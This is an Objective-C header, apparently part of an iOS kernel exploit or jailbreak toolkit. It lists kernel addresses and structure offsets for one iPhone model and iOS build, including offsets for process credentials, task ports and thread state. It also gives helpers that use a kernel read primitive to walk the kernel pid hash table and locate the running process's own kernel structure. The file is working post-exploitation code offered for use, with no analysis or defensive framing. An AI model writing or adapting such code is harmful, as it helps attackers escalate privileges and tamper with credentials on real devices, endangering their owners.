// Sources/Modules/KPStage3KernelHelpers.h
#import <Foundation/Foundation.h>
#import <sys/sysctl.h>
#import <unistd.h>
#import "krw.h"

NS_ASSUME_NONNULL_BEGIN

// Verified static addresses and offsets for iPhone16,1 / 24A446 (iOS 27.0.1, T8122).
static const uint64_t KP24A446StaticKernelBase = 0xfffffff00700c000ULL;
static const uint64_t KP24A446AllprocUnslid = 0xfffffff00b364580ULL;
static const uint64_t KP24A446KernprocUnslid = 0xfffffff007d93358ULL;
static const uint64_t KP24A446PidHashDescUnslid = 0xfffffff00b3a4208ULL;
static const uint64_t KP24A446SocketDebugUnslid = 0xfffffff00b3643b8ULL;
static const uint64_t KP24A446SPTMArgsPtrUnslid = 0xfffffff007d926b0ULL;
static const uint64_t KP24A446ROZoneBoundsUnslid = 0xfffffff007cef0f0ULL;
static const uint64_t KP24A446PAPTRangesUnslid = 0xfffffff007d18e00ULL;
static const uint64_t KP24A446PAPTRangeCountUnslid = 0xfffffff007d18e08ULL;
static const uint64_t KP24A446VMFirstPhysUnslid = 0xfffffff007d18df0ULL;
static const uint64_t KP24A446VMLastPhysUnslid = 0xfffffff007d18df8ULL;
static const uint64_t KP24A446VMFirstPhysPPNUnslid = 0xfffffff007d18000ULL;
static const uint64_t KP24A446PmapPagesUnslid = 0xfffffff007d18010ULL;

static const uint32_t KP24A446ProcListNextOffset = 0x0;
static const uint32_t KP24A446ProcROOffset = 0x18;
static const uint32_t KP24A446ProcPidOffset = 0x60;
static const uint32_t KP24A446ProcPidHashLinkOffset = 0xa0;
static const uint32_t KP24A446ProcFdOffset = 0xf8;
static const uint32_t KP24A446ProcTaskOffset = 0x768;

static const uint32_t KP24A446ProcROProcOffset = 0x0;
static const uint32_t KP24A446ProcROTaskOffset = 0x8;
static const uint32_t KP24A446ProcROUcredOffset = 0x30;

static const uint32_t KP24A446UcredCrRwOffset = 0x0;
static const uint32_t KP24A446UcredPosixOffset = 0x18;
static const uint32_t KP24A446UcredLabelOffset = 0x78;
static const uint32_t KP24A446UcredRWRefOffset = 0x0;
static const uint32_t KP24A446UcredRWCredOffset = 0x8;

static const uint32_t KP24A446TaskMapOffset = 0x28;
static const uint32_t KP24A446TaskThreadsOffset = 0x50;
static const uint32_t KP24A446TaskItkSpaceOffset = 0x310;
static const uint32_t KP24A446TaskBsdInfoROOffset = 0x3c8;
static const uint32_t KP24A446TaskExcGuardOffset = 0x614;
static const uint32_t KP24A446VMMapPmapOffset = 0x58;
static const uint32_t KP24A446IPCSpaceIsTableOffset = 0x48;
static const uint32_t KP24A446IPCSpaceIsTaskOffset = 0x50;
static const uint32_t KP24A446IPCEntryObjectOffset = 0x0;
static const uint32_t KP24A446IPCEntrySize = 0x18;
static const uint32_t KP24A446IPCPortKobjectOffset = 0x50;
static const uint32_t KP24A446ThreadCpuDataOffset = 0x1b8;
static const uint32_t KP24A446ThreadTaskThreadsOffset = 0x400;
static const uint32_t KP24A446ThreadTroOffset = 0x410;
static const uint32_t KP24A446ThreadAstOffset = 0x42c;
static const uint32_t KP24A446ThreadTroOwnerOffset = 0x0;
static const uint32_t KP24A446ThreadTroCredOffset = 0x8;
static const uint32_t KP24A446ThreadTroProcOffset = 0x18;
static const uint32_t KP24A446ThreadTroTaskOffset = 0x28;
static const uint32_t KP24A446CpuPendingAstOffset = 0x4c;

static inline NSString *KPS3SysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size < 2) return @"?";
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) return @"?";
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

static inline uint64_t KPStripKernelPtr39(uint64_t raw) {
    const uint64_t mask = UINT64_C(0x7fffffffff);
    uint64_t value = raw & mask;
    return (value & UINT64_C(0x4000000000)) ? (value | ~mask) : value;
}

static inline BOOL KPIsKernelPtr39(uint64_t value) {
    return value != 0 &&
        (value & UINT64_C(0xffffff8000000000)) == UINT64_C(0xffffff8000000000);
}

static inline BOOL KPRead64(uint64_t kaddr, uint64_t *outVal) {
    if (!outVal) return NO;
    return krw_kreadbuf(kaddr, outVal, sizeof(uint64_t)) == KRWStatusOK;
}

static inline BOOL KPRead32(uint64_t kaddr, uint32_t *outVal) {
    if (!outVal) return NO;
    return krw_kreadbuf(kaddr, outVal, sizeof(uint32_t)) == KRWStatusOK;
}

static inline BOOL KPReadBuf(uint64_t kaddr, void *outBuf, size_t size) {
    if (!outBuf || size == 0) return NO;
    return krw_kreadbuf(kaddr, outBuf, size) == KRWStatusOK;
}

static inline BOOL KPS3BeginBulkSession(NSMutableString * _Nullable log) {
    KRWInfo info = krw_info();
    if (info.sourceGuardSize == 0 || info.bulkReadWindowSize == 0) {
        return NO;
    }
    int st = krw_kread_bulk_session_begin();
    if (st == KRWStatusOK) {
        return YES;
    }
    if (log) {
        [log appendFormat:@"  bulk_session_begin skipped (status=%d: %@)\n",
         st, krw_last_error()];
    }
    return NO;
}

static inline void KPS3EndBulkSession(BOOL active, NSMutableString * _Nullable log) {
    if (!active) return;
    int st = krw_kread_bulk_session_end();
    if (st != KRWStatusOK && log) {
        [log appendFormat:@"  WARN: bulk_session_end failed (status=%d: %@)\n",
         st, krw_last_error()];
    }
}

static inline uint64_t KPS3FindProcByPid24A446(uint32_t pid, uint64_t slide, NSMutableString *log) {
    uint64_t desc = 0;
    if (!KPRead64(KP24A446PidHashDescUnslid + slide, &desc)) {
        [log appendString:@"  pid_hash_descriptor read failed\n"];
        return 0;
    }
    unsigned shift = (unsigned)((desc >> 48) & 0xffU);
    if (shift < 32 || shift > 63) {
        [log appendFormat:@"  pid_hash_descriptor invalid shift=%u raw=0x%llx\n", shift, (unsigned long long)desc];
        return 0;
    }
    uint64_t mask = UINT64_MAX >> shift;
    uint64_t hashTable = KPStripKernelPtr39(desc);
    if (!KPIsKernelPtr39(hashTable) || (hashTable & 7) != 0 || mask < 7 || mask > UINT32_MAX) {
        [log appendFormat:@"  invalid hashTable=0x%llx mask=0x%llx\n",
         (unsigned long long)hashTable, (unsigned long long)mask];
        return 0;
    }
    // XNU pid_hash mix (aligned with Terminus SocketPIDHash)
    uint32_t h = pid;
    h ^= h >> 16;
    h *= 0x7feb352dU;
    h ^= h >> 15;
    h *= 0x846ca68bU;
    h ^= h >> 16;
    uint64_t bucket = (uint64_t)h & mask;
    uint64_t rawLink = 0;
    if (!KPRead64(hashTable + bucket * 8ULL, &rawLink)) {
        [log appendFormat:@"  pid_hash bucket[%llu] read failed\n",
         (unsigned long long)bucket];
        return 0;
    }
    for (unsigned depth = 0; depth < 32 && rawLink; depth++) {
        uint64_t link = KPStripKernelPtr39(rawLink);
        if (!KPIsKernelPtr39(link) || (link & 7) != 0 || link < KP24A446ProcPidHashLinkOffset) break;
        uint64_t proc = link - KP24A446ProcPidHashLinkOffset;
        uint32_t foundPid = 0;
        if (!KPRead32(proc + KP24A446ProcPidOffset, &foundPid)) {
            [log appendFormat:@"  pid_hash p_pid read failed at proc=0x%llx\n",
             (unsigned long long)proc];
            break;
        }
        if (foundPid == pid) {
            return proc;
        }
        if (!KPRead64(link, &rawLink)) {
            [log appendFormat:@"  pid_hash next link read failed at 0x%llx\n",
             (unsigned long long)link];
            break;
        }
    }
    [log appendFormat:@"  pid=%u not found in bucket=%llu\n",
     pid, (unsigned long long)bucket];
    return 0;
}

static inline uint64_t KPFindSelfProc24A446(uint64_t slide, NSMutableString *log) {
    return KPS3FindProcByPid24A446((uint32_t)getpid(), slide, log);
}

NS_ASSUME_NONNULL_END
